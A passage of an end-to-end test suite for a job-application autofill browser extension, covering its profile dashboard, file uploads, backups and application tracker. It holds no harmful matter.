it('dashboard: blanks around a text are cut off, in every kind of box', async (chrome) => {
  await chrome.reset({ profile: { customAnswers: [{ question: 'greatest strength', answer: 'Patience' }] } });
  const page = await dashboard(chrome);
  await set(page, '[data-path="personal.firstName"]', ' Robin ');
  await set(page, `${entry('experience', 1)} [data-field="company"]`, ' Fabrikam ');
  await set(page, `${entry('customAnswers', 1)} [data-field="question"]`, ' biggest strength ');
  await page.focus('[data-path="personal.email"]');
  await eventually(async () => { const p = await profileOf(chrome); return [p.personal.firstName, p.experience[0].company, p.customAnswers[0].question]; }, ['Robin', 'Fabrikam', 'biggest strength']);
  assert.equal(await value(page, `${entry('experience', 1)} [data-field="company"]`), 'Fabrikam');
  await page.close();
});

it('dashboard: two digits of a year are completed, an impossible year is refused, and nothing half typed is stored', async (chrome) => {
  await chrome.reset();
  const page = await dashboard(chrome), start = `${entry('experience', 2)} [data-field="startDate"]`, end = `${entry('experience', 2)} [data-field="endDate"]`, soon = '[data-path="preferences.earliestStartDate"]';
  const said = async () => { const p = await profileOf(chrome); return [p.experience[1].startDate, p.preferences.earliestStartDate]; };
  await month(page, start, '03', '20');
  await sleep(800); // a pause, long enough for the page to save
  assert.deepEqual(await said(), ['2018-06', '2027-03-15'], 'the 20 was only the beginning of 2019 or 2020');
  await page.keyboard.type('19');
  await eventually(said, ['2019-03', '2027-03-15']);
  await page.focus(soon);
  await month(page, start, '04', '17');
  await page.focus(soon);
  await eventually(said, ['2017-04', '2027-03-15'], 'two digits');
  assert.equal(await value(page, start), '2017-04');
  await says(page, `${entry('experience', 2)} [data-subtitle]`, /Apr 2017/);
  await page.keyboard.type('050128');
  await page.keyboard.press('Enter');
  await eventually(said, ['2017-04', '2028-05-01'], 'the first day of work');
  // An impossible year
  await month(page, start, '06', '1820');
  await page.focus(soon);
  await says(page, around(start), /year 1820/);
  assert.equal(await page.$eval(start, (e) => e.getAttribute('aria-invalid')), 'true');
  await sleep(700);
  assert.deepEqual(await said(), ['2017-04', '2028-05-01'], 'what was known stays');
  // The end before the start: pointed out, not refused
  await month(page, start, '06', '2022');
  await page.focus(soon);
  await eventually(said, ['2022-06', '2028-05-01']);
  await says(page, around(end), /before the start/i);
  assert.doesNotMatch(await text(page, around(start)), /1820/);
  clean(page);
  await page.close();
});

it('dashboard: beside a salary, a grade or a phone number that isn’t a plain number stands what a form gets', async (chrome) => {
  await chrome.reset();
  const page = await dashboard(chrome), pay = '[data-path="preferences.desiredSalary"]', phone = '[data-path="personal.phone"]', gpa = `${entry('education', 1)} [data-field="gpa"]`, away = '[data-path="preferences.noticePeriod"]';
  for (const [sel, typed, want] of [
    [pay, '120k', /120000/], [pay, '110-120k', /110000/], [pay, 'Negotiable', /number stay empty/], [pay, '5000', /per month/i], [gpa, '3,8', /3\.8/], [gpa, 'First class', /number stay empty/], [gpa, '8.7', /out of/],
    [phone, '512.555.0143 ext. 12', /5125550143.*extension|extension.*5125550143/i], [phone, '5125550143 or 5125550144', /one phone number/],
  ]) { await set(page, sel, typed); await page.focus(away); await says(page, around(sel), want, `for ${typed}`); }
  await eventually(async () => { const p = await profileOf(chrome); return [p.preferences.desiredSalary, p.education[0].gpa, p.personal.phone]; }, ['5000', '8.7', '5125550143 or 5125550144'], 'it stays as it was typed');
  await page.select('[data-path="preferences.salaryPeriod"]', 'month');
  await eventually(() => text(page, around(pay)), 'Desired salary', 'what 5000 is for has been said');
  for (const [sel, typed] of [[pay, '120000'], [pay, '$120,000'], [pay, '120.000 €'], [gpa, '3.8'], [gpa, '3.8/4.0'], [phone, '(512) 555-0143'], [phone, '+1 512 555 0143']]) { await set(page, sel, typed); await page.focus(away); await eventually(() => page.$eval(around(sel), (l) => l.querySelectorAll('.slip, .note').length), 0, `${typed} needs no words`); }
  await says(page, '#saveState', /All changes saved/);
  clean(page);
  await page.close();
});

/** "Work experience" with "+ Add another", as on many boards. */
const WORK = `<fieldset><legend>Work experience</legend><div id="jobs"></div><button type="button" id="add">+ Add another</button></fieldset>
<script>let n = 0; const add = () => { const d = document.createElement('div'); d.className = 'job'; const i = n++; d.innerHTML = '<h3>Job ' + (i + 1) + '</h3><label>Company name *<input required name="company' + i + '"></label><label>Job title *<input required name="title' + i + '"></label><label>Start date<input type="month" name="start' + i + '"></label>'; document.getElementById('jobs').append(d); }; document.getElementById('add').onclick = add; add();</script>`;
it('dashboard: a card that was added and left empty changes nothing: not the forms, not the strength of the profile', async (chrome) => {
  await chrome.reset({ profile: { education: [] } });
  const page = await dashboard(chrome), strength = await page.$eval('#ring', (r) => r.dataset.v);
  await click(page, '[data-add="experience"]');
  await click(page, '[data-add="education"]');
  await eventually(async () => { const p = await profileOf(chrome); return [p.experience.length, p.education.length]; }, [3, 1]);
  assert.equal(await page.$eval('#ring', (r) => r.dataset.v), strength);
  const tab = await chrome.open({ url: 'https://jobs.example.com/10', html: plain('Analyst', FORM(`<label for="cc">Current company</label><input id="cc" name="cc">${WORK}`)), keep: true });
  await tab.fill();
  const { cc, company0, company1, company2 } = await tab.answers();
  assert.deepEqual([cc, company0, company1, company2], ['Northwind Analytics', 'Northwind Analytics', 'Contoso Retail', undefined]);
  await tab.close();
  clean(page);
  await page.close();
});

it('dashboard: a student says so, and keeps the date they expect to finish', async (chrome) => {
  await chrome.reset({ profile: { education: [{ school: 'Lakeside College', degree: "Bachelor's", fieldOfStudy: 'Biology', minor: '', gpa: '', location: '', startDate: '2023-09', endDate: '', current: true }] } });
  const page = await dashboard(chrome), card = entry('education', 1), year = new Date().getFullYear() + 1;
  assert.equal(await value(page, `${card} [data-field="current"]`), true);
  await says(page, card, /still studying here/i);
  await month(page, `${card} [data-field="endDate"]`, '05', String(year));
  await eventually(async () => { const [e] = (await profileOf(chrome)).education; return [e.endDate, e.current]; }, [`${year}-05`, true]);
  await says(page, `${card} [data-subtitle]`, new RegExp(`May ${year} \\(expected\\)`));
  // For a job it stays as it was: the present one has no end
  assert.deepEqual(await page.$$eval('[data-list="experience"] [data-field="endDate"]', (all) => all.map((e) => e.disabled)), [true, false]);
  clean(page);
  await page.close();
});

it('dashboard: other links can be seen, added and removed', async (chrome) => {
  await chrome.reset({ profile: { links: { other: [{ label: 'Blog', url: 'https://blog.example.com' }] } } });
  const page = await dashboard(chrome), links = async () => (await profileOf(chrome)).links.other.map((l) => `${l.label} ${l.url}`);
  assert.equal(await value(page, `${entry('links', 1)} [data-field="url"]`), 'https://blog.example.com');
  await click(page, '[data-add="links"]');
  await page.keyboard.type('Talks');
  await page.keyboard.press('Tab');
  await page.keyboard.type('talks.example.com');
  await eventually(links, ['Blog https://blog.example.com', 'Talks talks.example.com']);
  await click(page, `${entry('links', 1)} [data-remove]`);
  await eventually(links, ['Talks talks.example.com']);
  clean(page);
  await page.close();
});

it('dashboard: what was removed comes back with “Undo”, and the keyboard goes on where it was', async (chrome) => {
  await chrome.reset({ profile: { customAnswers: [{ question: 'greatest strength', answer: 'Patience', isRegex: false }] } });
  const page = await dashboard(chrome), jobs = async () => (await profileOf(chrome)).experience.map((e) => e.title), at = () => page.evaluate(() => { const e = document.activeElement, n = e.closest('.entry'); return `${n ? n.querySelector('[data-field="title"]')?.value : ''}|${e.dataset.move ?? (e.matches('[data-remove]') ? 'remove' : e.dataset.add ?? e.id)}`; });
  await page.focus(`${entry('experience', 2)} [data-move="-1"]`);
  await page.keyboard.press('Enter');
  await eventually(jobs, ['Data Analyst', 'Senior Data Analyst']);
  assert.equal(await at(), 'Data Analyst|1', 'on top it can only go down');
  await page.focus(`${entry('experience', 1)} [data-remove]`);
  await page.keyboard.press('Enter');
  await says(page, '#toast', /removed.*undo/i);
  await eventually(jobs, ['Senior Data Analyst']);
  await page.keyboard.press('Enter'); // the keyboard is on "Undo"
  await eventually(jobs, ['Data Analyst', 'Senior Data Analyst'], 'in its old place');
  assert.equal(await at(), 'Data Analyst|remove');
  // With the mouse, and something else is changed before "Undo"
  await (await page.$(`${entry('experience', 2)} [data-remove]`)).click();
  await set(page, `${entry('experience', 1)} [data-field="title"]`, 'Analyst');
  await (await page.$('#toast button')).click();
  await eventually(jobs, ['Analyst', 'Senior Data Analyst']);
  await click(page, `${entry('customAnswers', 1)} [data-remove]`);
  await eventually(async () => (await profileOf(chrome)).customAnswers.length, 0);
  await click(page, '#toast button');
  await eventually(async () => (await profileOf(chrome)).customAnswers.map((c) => c.answer), ['Patience']);
  clean(page);
  await page.close();
});

it('dashboard: a learned answer is called what it is; a phrase that is in many questions, and a pattern that can’t work, are pointed out', async (chrome) => {
  await chrome.reset({ profile: { customAnswers: [{ question: 'What is your favourite colour?', answer: 'Green', source: 'learned', key: 'what is your favourite colour', learnedFrom: 'jobs.lever.co', updatedAt: 1 }, { question: 'greatest strength', answer: 'Patience', isRegex: false },
    { question: 'When was that?', answer: 'In 2019', source: 'learned', key: 'when was that', learnedFrom: 'jobs.lever.co', updatedAt: 1, under: { question: 'Have you ever lived abroad?', answer: 'Yes' } }] } });
  const page = await dashboard(chrome), learned = entry('customAnswers', 1), own = entry('customAnswers', 2), question = `${own} [data-field="question"]`;
  await says(page, learned, /When the question is like/);
  assert.doesNotMatch(await text(page, learned), /contains|expression/);
  await says(page, entry('customAnswers', 3), /stands under “Have you ever lived abroad\?”/, 'alone it means nothing');
  await says(page, own, /When the question contains/);
  for (const [typed, want] of [['start date', /in many questions/], ['experience', /in many questions/], ['biggest weakness', null], ['(favourite colour', null]]) {
    await set(page, question, typed);
    await page.focus(`${own} [data-field="answer"]`);
    if (want) await says(page, around(question), want); else await eventually(() => text(page, around(question)), 'When the question contains…');
  }
  await click(page, `${own} [data-field="isRegex"]`);
  await says(page, around(question), /can.t be read/);
  await set(page, question, '^(\\w+\\s?)+$');
  await page.focus(`${own} [data-field="answer"]`);
  await says(page, around(question), /too slow|take too long/i);
  await says(page, '#saveState', /All changes saved/);
  clean(page);
  await page.close();
});

it('dashboard: a new custom answer is written with pauses, and another tab learns one meanwhile: every word arrives', async (chrome) => {
  await chrome.reset();
  const page = await dashboard(chrome), learn = (question) => chrome.send({ type: 'hasanify:learnAnswer', question, answer: 'Green', kind: 'text', host: 'jobs.example.com' });
  await click(page, '[data-add="customAnswers"]');
  await sleep(700);
  await page.keyboard.type('greatest strength');
  await sleep(700);
  await page.keyboard.press('Tab');
  await page.keyboard.type('I explain ');
  await learn('What is your favourite colour?');
  await sleep(700);
  await page.keyboard.type('numbers clearly');
  await eventually(async () => (await profileOf(chrome)).customAnswers.map((c) => `${c.question}: ${c.answer}`).sort(), ['What is your favourite colour?: Green', 'greatest strength: I explain numbers clearly']);
  clean(page);
  await page.close();
});

it('dashboard: two of them open: what is changed in each is kept', async (chrome) => {
  await chrome.reset();
  const a = await dashboard(chrome), b = await dashboard(chrome);
  await a.bringToFront();
  await set(a, '[data-path="personal.phone"]', '5125550166');
  await set(a, `${entry('experience', 1)} [data-field="title"]`, 'Lead Analyst');
  await eventually(() => value(b, '[data-path="personal.phone"]'), '5125550166', 'the other one shows it');
  await b.bringToFront();
  await set(b, '[data-path="preferences.noticePeriod"]', '1 month');
  await set(b, `${entry('experience', 2)} [data-field="title"]`, 'Analyst');
  await eventually(async () => { const p = await profileOf(chrome); return [p.personal.phone, p.preferences.noticePeriod, p.experience.map((e) => e.title)]; }, ['5125550166', '1 month', ['Lead Analyst', 'Analyst']]);
  // Both have something unsaved in the same list at the same moment
  await Promise.all([a.evaluate(() => { const t = document.querySelector('[data-list="experience"] [data-field="location"]'); t.value = 'Dallas'; t.dispatchEvent(new Event('input', { bubbles: true })); }), b.evaluate(() => document.querySelector('[data-add="experience"]').click())]);
  await eventually(async () => (await profileOf(chrome)).experience.map((e) => `${e.title} ${e.location}`), [' ', 'Lead Analyst Dallas', 'Analyst Dallas, TX']);
  clean(a); clean(b);
  await a.close(); await b.close();
});

// ── The dashboard: questions that come up in every application ──

const pressed = (page, key) => page.$eval(`[data-bool="${key}"] [aria-pressed="true"]`, (b) => b.textContent);
const offered = (page, key) => page.$$eval(`[data-bool="${key}"] button`, (all) => all.map((b) => b.textContent));
const shown = (page, sel) => page.$eval(sel, (e) => e.checkVisibility());

it('dashboard: common questions are answered once and kept, and “Ask me” takes an answer back', async (chrome) => {
  await chrome.reset();
  let page = await dashboard(chrome, '#common');
  await says(page, '#nav a[href="#common"]', /Common questions/);
  assert.equal(await pressed(page, 'screening.onsite'), 'Ask me', 'nothing is assumed');
  assert.equal(await shown(page, '[data-path="screening.onsiteDays"]'), false, 'how many days matters only to somebody who said yes');
  await click(page, '[data-bool="screening.onsite"] button', 'Yes');
  assert.equal(await shown(page, '[data-path="screening.onsiteDays"]'), true);
  await page.select('[data-path="screening.onsiteDays"]', '3');
  await click(page, '[data-bool="screening.travel"] button', 'Yes');
  await page.select('[data-path="screening.travelShare"]', '25%');
  await click(page, '[data-bool="screening.weekends"] button', 'No');
  await click(page, '[data-bool="screening.convicted"] button', 'No');
  const said = async () => { const x = (await profileOf(chrome)).screening; return [x.onsite, x.onsiteDays, x.travel, x.travelShare, x.weekends, x.convicted, x.remote, x.dismissed]; };
  await eventually(said, [true, '3', true, '25%', false, false, null, null]);
  await page.close();

  page = await dashboard(chrome, '#common');
  assert.deepEqual([await pressed(page, 'screening.onsite'), await value(page, '[data-path="screening.onsiteDays"]'), await pressed(page, 'screening.weekends'), await pressed(page, 'screening.convicted')], ['Yes', '3', 'No', 'No']);
  await click(page, '[data-bool="screening.convicted"] button', 'Ask me');
  await click(page, '[data-bool="screening.travel"] button', 'Ask me');
  assert.equal(await shown(page, '[data-path="screening.travelShare"]'), false);
  await eventually(said, [true, '3', null, '25%', false, null, null, null]);
  clean(page);
  await page.close();
});

it('dashboard: what would have to be explained can only be answered with “No” or left to the applicant', async (chrome) => {
  await chrome.reset({ profile: { screening: { dismissed: true } } }); // set by an import: it still means "ask me"
  const page = await dashboard(chrome, '#common');
  for (const key of ['nonCompete', 'relatives', 'governmentOfficial', 'outsideBusiness', 'convicted', 'dismissed', 'accommodation']) assert.deepEqual(await offered(page, `screening.${key}`), ['No', 'Ask me'], key);
  for (const key of ['onsite', 'remote', 'travel', 'weekends', 'nights', 'onCall', 'driversLicense', 'ownVehicle', 'contactEmployer', 'backgroundCheck', 'drugTest']) assert.deepEqual(await offered(page, `screening.${key}`), ['Yes', 'No', 'Ask me'], key);
  assert.deepEqual(await offered(page, 'screening.essentialFunctions'), ['Yes', 'Ask me']);
  assert.equal(await pressed(page, 'screening.dismissed'), 'Ask me');
  assert.equal(await page.$eval('[data-bool="screening.convicted"]', (e) => `${e.getAttribute('role')} ${e.getAttribute('aria-label')}`), 'group Have you ever been convicted of a crime?', 'a screen reader hears the question with the buttons');
  clean(page);
  await page.close();
});

it('dashboard: present salary, pay period, kind of work, countries, and the longer answers about origin and service', async (chrome) => {
  await chrome.reset();
  let page = await dashboard(chrome, '#preferences');
  await set(page, '[data-path="preferences.currentSalary"]', '98000');
  await page.select('[data-path="preferences.salaryPeriod"]', 'month');
  await page.select('[data-path="preferences.employmentType"]', 'Full-time');
  await page.focus('[data-chips="workAuthorization.countries"] input');
  await page.keyboard.type('Canada,Ireland,');
  await set(page, '[data-path="diversity.raceDetail"]', 'Vietnamese');
  await page.select('[data-path="diversity.veteranStatus"]', 'I have never served in the military');
  const said = async () => { const p = await profileOf(chrome); return [p.preferences.currentSalary, p.preferences.salaryPeriod, p.preferences.employmentType, p.workAuthorization.countries, p.diversity.raceDetail, p.diversity.veteranStatus]; };
  await eventually(said, ['98000', 'month', 'Full-time', ['Canada', 'Ireland'], 'Vietnamese', 'I have never served in the military']);
  await page.close();
  page = await dashboard(chrome, '#preferences');
  assert.deepEqual([await value(page, '[data-path="preferences.salaryPeriod"]'), await value(page, '[data-path="preferences.employmentType"]')], ['month', 'Full-time']);
  assert.equal(await page.$eval('[data-path="preferences.salaryPeriod"]', (e) => e.selectedOptions[0].textContent), 'per month');
  clean(page);
  await page.close();
});

// ── The dashboard: files and backups ──

const onDisk = (name, bytes) => { const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'hasanify-file-')), file = path.join(dir, name); fs.writeFileSync(file, bytes); return file; };

it('dashboard: a resume is uploaded, attached to the next application, replaced and removed', async (chrome) => {
  await chrome.reset({ profile: { documents: { resume: null } } });
  const page = await dashboard(chrome, '#documents'), upload = async (file) => (await page.$('[data-file="resume"] input')).uploadFile(file);
  assert.equal(await page.$eval('[data-file="resume"]', (d) => d.classList.contains('has-file')), false);
  await upload(onDisk('Kim_CV.pdf', Buffer.alloc(2048, 65)));
  await says(page, '[data-file="resume"] [data-name]', /^Kim_CV\.pdf$/);
  await says(page, '[data-file="resume"] [data-size]', /^2 KB/);
  const tab = await chrome.open({ url: 'https://jobs.example.com/3', html: plain('Cook', FORM('<label for="cv">Resume</label><input id="cv" name="cv" type="file">')), keep: true });
  await tab.fill();
  assert.equal((await tab.answers()).cv, 'Kim_CV.pdf');
  await tab.close();
  await upload(onDisk('Kim_CV_2.docx', Buffer.alloc(3 * 1048576, 65)));
  await says(page, '[data-file="resume"] [data-name]', /^Kim_CV_2\.docx$/);
  await says(page, '[data-file="resume"] [data-size]', /^3(\.\d)? MB/);
  await set(page, '[data-path="personal.address.city"]', 'Dallas');
  await eventually(async () => { const p = await profileOf(chrome); return [p.personal.address.city, p.documents.resume?.fileName]; }, ['Dallas', 'Kim_CV_2.docx']);
  await page.reload();
  await says(page, '[data-file="resume"] [data-name]', /^Kim_CV_2\.docx$/, 'after a reload');
  await click(page, '[data-file="resume"] [data-forget]');
  await eventually(async () => (await profileOf(chrome)).documents.resume, null);
  assert.equal(await page.$eval('[data-file="resume"]', (d) => d.classList.contains('has-file')), false);
  await upload(onDisk('Kim_CV.pdf', Buffer.alloc(11e6, 65)));
  await says(page, '#toast', /10 MB/);
  assert.equal((await profileOf(chrome)).documents.resume, null);
  clean(page);
  await page.close();
});

/** Press what opens the file window, and choose this file in it. */
const choose = async (page, sel, file) => { const [window] = await Promise.all([page.waitForFileChooser({ timeout: 4000 }), page.click(sel)]); await window.accept([file]); };
/** Does this key open the file window? → the window, or null */
const fileWindow = async (page, key, timeout) => { const opens = page.waitForFileChooser({ timeout }).catch(() => null); await page.evaluate(() => 0); await page.keyboard.press(key); return opens; };
const drop = async (page, sel, file) => {
  const { x, y } = await (await page.$(sel)).boundingBox(), client = await page.createCDPSession(), data = { items: [], files: [path.resolve(file)], dragOperationsMask: 1 };
  for (const type of ['dragEnter', 'dragOver', 'drop']) await client.send('Input.dispatchDragEvent', { type, x: x + 40, y: y + 30, data });
};
const PDF = (words) => Buffer.from(`%PDF-1.4\n%${words}\n%%EOF`);
const resumeOf = async (chrome) => { const { file } = await chrome.send({ type: 'hasanify:getFile', kind: 'resume' }); return file && `${file.fileName}: ${Buffer.from(file.dataUrl.split(',')[1], 'base64').toString().split('\n')[1]}`; };

it('dashboard: the corrected resume is taken under the same name; what is no resume is refused and the old one stays', async (chrome) => {
  await chrome.reset({ profile: { documents: { resume: null } } });
  const page = await dashboard(chrome, '#documents'), zone = '[data-file="resume"]';
  const cv = onDisk('Kim_CV.pdf', PDF('first'));
  await choose(page, zone, cv);
  await says(page, '#toast', /Kim_CV\.pdf saved$/);
  assert.equal(await resumeOf(chrome), 'Kim_CV.pdf: %first');
  fs.writeFileSync(cv, PDF('corrected'));
  await choose(page, `${zone} [data-replace]`, cv);
  await eventually(() => resumeOf(chrome), 'Kim_CV.pdf: %corrected');
  const folder = path.join(path.dirname(onDisk('x', '')), 'My resumes');
  fs.mkdirSync(folder, { recursive: true });
  for (const [file, want] of [[onDisk('Empty.pdf', ''), /Empty\.pdf is empty/], [onDisk('holiday.png', Buffer.alloc(99, 7)), /PDF or Word/], [onDisk('Resume.pages', 'PK'), /PDF or Word/], [folder, /PDF or Word/]]) {
    await drop(page, zone, file);
    await says(page, '#toast.error', want);
    assert.equal(await resumeOf(chrome), 'Kim_CV.pdf: %corrected');
    await page.evaluate(() => endToast());
  }
  await drop(page, '#documents h2', onDisk('Beside.pdf', PDF('beside the box'))); // the browser would open it instead of this page
  await drop(page, zone, onDisk('Dropped.pdf', PDF('dropped')));
  await eventually(() => resumeOf(chrome), 'Dropped.pdf: %dropped');
  await choose(page, `${zone} [data-replace]`, onDisk('Renamed.pdf', 'a Pages document that somebody called .pdf'));
  await says(page, '#toast.error', /Renamed\.pdf.*doesn’t look like a PDF/);
  clean(page);
  await page.close();
});

it('dashboard: the resume is removed and replaced with the keyboard, and “Undo” brings it back', async (chrome) => {
  await chrome.reset();
  const page = await dashboard(chrome, '#documents'), zone = '[data-file="resume"]', before = await resumeOf(chrome), named = async () => (await profileOf(chrome)).documents.resume?.fileName ?? null;
  assert.match(before, /^Jordan/);
  for (const key of ['Enter', 'Space']) {
    await page.focus(`${zone} [data-replace]`);
    await page.keyboard.press('Tab');
    assert.equal(await fileWindow(page, key, 700), null, 'no file window');
    await says(page, '#toast', /removed.*undo/i);
    await eventually(named, null);
    await page.keyboard.press(key); // on "Undo"
    await eventually(() => resumeOf(chrome), before);
    assert.equal(await page.evaluate(() => document.activeElement.textContent), 'Remove');
  }
  await page.focus(`${zone} [data-replace]`);
  await (await fileWindow(page, 'Enter', 4000)).accept([onDisk('By_keyboard.pdf', PDF('typed'))]);
  await eventually(named, 'By_keyboard.pdf');
  clean(page);
  await page.close();
});

it('dashboard: when the profile can’t be loaded nothing is shown that could be saved over it', async (chrome) => {
  await chrome.reset();
  await chrome.send({ type: 'hasanify:getProfile' });
  const before = await stored(chrome, 'profile');
  await chrome.background(() => { const { local } = chrome.storage, get = local.get; local.get = () => Promise.reject(new Error('IO error')); self.repair = () => { local.get = get; }; });
  const page = await chrome.screen('options/options.html');
  await says(page, 'body', /couldn’t be loaded|can’t be loaded/i);
  assert.equal(await page.evaluate(() => [...document.querySelectorAll('input, textarea, select')].filter((e) => e.checkVisibility()).length), 0);
  await chrome.background(() => self.repair());
  await Promise.all([page.waitForNavigation(), page.click('#reloadBtn')]);
  await eventually(() => value(page, '[data-path="personal.firstName"]'), 'Jordan');
  await page.close();
  assert.deepEqual(await stored(chrome, 'profile'), before);
});

it('dashboard: an address with something else after the # opens like any other', async (chrome) => {
  await chrome.reset();
  const page = await dashboard(chrome, '#/personal');
  await chrome.send({ type: 'hasanify:learnAnswer', question: 'What is your favourite colour?', answer: 'Green', kind: 'text', host: 'jobs.example.com' });
  await eventually(() => value(page, `${entry('customAnswers', 1)} [data-field="answer"]`), 'Green', 'it still hears of what is learned elsewhere');
  clean(page);
  await page.close();
});

it('dashboard: a backup has the resume in it and brings everything back; another file is refused with a reason', async (chrome) => {
  await chrome.reset();
  let page = await dashboard(chrome);
  await page.evaluate(() => { window.blobs = []; const made = URL.createObjectURL; URL.createObjectURL = (b) => { window.blobs.push(b); return made.call(URL, b); }; });
  await click(page, '#exportBtn');
  const backup = await poll(() => page.evaluate(async () => (window.blobs[0] ? window.blobs[0].text() : '')));
  assert.equal(JSON.parse(backup).documents.resume.dataUrl, RESUME.dataUrl);
  await page.close();
  await chrome.reset({ profile: { personal: { firstName: 'Nobody' }, documents: { resume: null } } });
  page = await dashboard(chrome);
  await (await page.$('#importFile')).uploadFile(onDisk('holiday.json', '{"photos": 12}'));
  await says(page, '#toast', /profile/i);
  assert.equal((await profileOf(chrome)).personal.firstName, 'Nobody');
  await (await page.$('#importFile')).uploadFile(onDisk('hasanify-profile.json', backup));
  await eventually(async () => { const p = await profileOf(chrome); return [p.personal.firstName, p.documents.resume?.fileName]; }, ['Jordan', RESUME.fileName]);
  await eventually(() => value(page, '[data-path="personal.firstName"]'), 'Jordan', 'the page shows the old profile');
  await says(page, '#toast', /imported.*undo/i);
  await click(page, '#toast button');
  await eventually(async () => { const p = await profileOf(chrome); return [p.personal.firstName, p.documents.resume]; }, ['Nobody', null]);
  await eventually(() => value(page, '[data-path="personal.firstName"]'), 'Nobody');
  await page.close();
});

it('dashboard: a backup that was repaired is read under the same name; a resume in it that is only a link is none', async (chrome) => {
  await chrome.reset({ profile: { documents: { resume: null } } });
  const page = await dashboard(chrome), backup = { ...PROFILE, personal: { ...PROFILE.personal, firstName: 'Robin' }, documents: { ...PROFILE.documents, resume: { fileName: 'Robin_Resume.pdf', mimeType: 'application/pdf', dataUrl: 'https://drive.example.com/robin.pdf' } } };
  const file = onDisk('profile.json', JSON.stringify(backup).slice(0, -1));
  await choose(page, '#importBtn', file);
  await says(page, '#toast.error', /not a Hasanify profile/);
  fs.writeFileSync(file, JSON.stringify(backup));
  await choose(page, '#importBtn', file);
  await says(page, '#toast', /imported/i);
  assert.equal(await page.$eval('[data-file="resume"]', (d) => d.classList.contains('has-file')), false);
  const tab = await chrome.open({ url: 'https://jobs.example.com/4', html: plain('Cook', FORM('<label for="cv">Resume *</label><input id="cv" name="cv" type="file" required>')), keep: true });
  await tab.fill();
  const { f: first, cv } = await tab.answers();
  assert.deepEqual([first, cv], ['Robin', '']);
  await tab.close();
  clean(page);
  await page.close();
});

// ── The dashboard: applications ──

const APP = (id, more = {}) => ({ id, status: 'applied', title: `Job ${id}`, company: `Company ${id}`, url: `https://jobs.example.com/${id}`, savedAt: Date.now(), appliedAt: Date.now(), history: [], ...more });
const LOG = (n) => ({ type: 'hasanify:logApplication', app: { url: `https://jobs.example.com/new-${n}`, title: `New ${n}`, company: `New Company ${n}` } });
const appsBy = async (chrome, key) => Object.fromEntries((await stored(chrome, 'applications')).map((a) => [a.id.length > 3 ? a.title : a.id, a[key]]));

it('tracker: status, reminder and notes are changed while applications are being logged: nothing is lost', async (chrome) => {
  await chrome.reset({ storage: { 'hasanify.applications': [APP('1'), APP('2', { followUpAt: Date.now() - 1000 })] } });
  const page = await dashboard(chrome, '#applications'), row = (id) => `.app-row:has(a[href$="/${id}"])`;
  await poll(() => page.$(row('1')));
  await Promise.all([page.select(`${row('1')} .app-status`, 'interview'), chrome.send(LOG(1))]);
  await Promise.all([click(page, '#appFollowups [data-act="done"]'), chrome.send(LOG(2))]);
  await eventually(() => appsBy(chrome, 'status'), { 1: 'interview', 2: 'applied', 'New 1': 'applied', 'New 2': 'applied' });
  assert.ok((await appsBy(chrome, 'followedUpAt'))['2']);
  await eventually(() => page.$$eval('.app-row', (all) => all.length), 4);
  await says(page, '#appTally .tally-cell b', /^4$/);
  // Half a note is written when the next application is logged
  await click(page, `${row('1')} [data-act="notes"]`);
  await page.waitForSelector('.app-notes textarea');
  await page.focus('.app-notes textarea');
  await page.keyboard.type('Spoke to ');
  await chrome.send(LOG(3));
  await eventually(() => page.$$eval('.app-row', (all) => all.length), 5);
  await page.keyboard.type('Dana');
  assert.equal(await value(page, '.app-notes textarea'), 'Spoke to Dana');
  await page.close();
  await eventually(async () => (await appsBy(chrome, 'notes'))['1'], 'Spoke to Dana', 'a note that was typed just before closing');
  clean(page);
});

it('tracker: an application is added by hand and deleted; dates can be moved', async (chrome) => {
  await chrome.reset({ storage: { 'hasanify.applications': [APP('1')] } });
  const page = await dashboard(chrome, '#applications');
  await click(page, '#appAddBtn');
  await set(page, '#appAddForm [name=company]', 'Fabrikam');
  await set(page, '#appAddForm [name=title]', 'Editor');
  await set(page, '#appAddForm [name=url]', 'jobs.example.com/editor');
  await page.keyboard.press('Enter');
  await eventually(async () => (await stored(chrome, 'applications')).map((a) => [a.company, a.title, a.status, a.url, !!a.followUpAt]), [['Company 1', 'Job 1', 'applied', 'https://jobs.example.com/1', false], ['Fabrikam', 'Editor', 'applied', 'https://jobs.example.com/editor', true]]);
  await page.$eval('.app-row:has(a[href$="/1"]) .app-follow', (d) => { d.value = '2027-02-01'; d.dispatchEvent(new Event('change', { bubbles: true })); });
  await eventually(async () => new Date((await appsBy(chrome, 'followUpAt'))['1']).toDateString(), 'Mon Feb 01 2027');
  await click(page, '.app-row:has(a[href$="/1"]) [data-act="del"]');
  await eventually(async () => (await stored(chrome, 'applications')).map((a) => a.company), ['Fabrikam']);
  await eventually(() => page.$$eval('.app-row', (all) => all.length), 1);
  clean(page);
  await page.close();
});

const rowOf = (id) => `.app-row:has(a[href$="/${id}"])`;
const filterOf = (page) => page.$eval('#appFilter [aria-pressed="true"]', (b) => b.dataset.filter);

it('tracker: with notes open the search is a search, and after writing a note one click is enough', async (chrome) => {
  await chrome.reset({ storage: { 'hasanify.applications': [APP('1', { company: 'Acme', notes: 'Recruiter: Dana' }), APP('2'), APP('3')] } });
  const page = await dashboard(chrome, '#applications'), notes = async () => (await appsBy(chrome, 'notes'))['1'];
  await page.click(`${rowOf('1')} [data-act="notes"]`);
  await page.click('#appSearch');
  await page.keyboard.type('acme', { delay: 60 });
  await eventually(() => page.$$eval('.app-row', (all) => all.length), 1);
  assert.equal(await value(page, '#appSearch'), 'acme');
  assert.equal(await value(page, '.app-notes textarea'), 'Recruiter: Dana');
  await set(page, '#appSearch', '');
  await page.keyboard.press('Backspace');
  await eventually(() => page.$$eval('.app-row', (all) => all.length), 3);
  // A press takes a moment, and in this moment the note is stored
  await page.focus('.app-notes textarea');
  await page.keyboard.press('End');
  await page.keyboard.type(', call on Monday');
  const { x, y, width, height } = await (await page.$(`${rowOf('2')} [data-act="notes"]`)).boundingBox();
  await page.mouse.move(x + width / 2, y + height / 2);
  await page.mouse.down();
  await eventually(notes, 'Recruiter: Dana, call on Monday');
  await sleep(150);
  await page.mouse.up();
  await eventually(() => page.$$eval('.app-notes', (all) => all.map((n) => n.closest('.app-row').querySelector('.app-co').textContent)), ['Company 2']);
  clean(page);
  await page.close();
});

it('tracker: a date and a status are chosen with the keyboard, without half of them being stored', async (chrome) => {
  await chrome.reset({ storage: { 'hasanify.applications': [APP('1'), APP('2')] } });
  const page = await dashboard(chrome, '#applications'), box = `${rowOf('1')} .app-follow`, list = `${rowOf('1')} .app-status`, at = () => page.evaluate(() => document.activeElement.className);
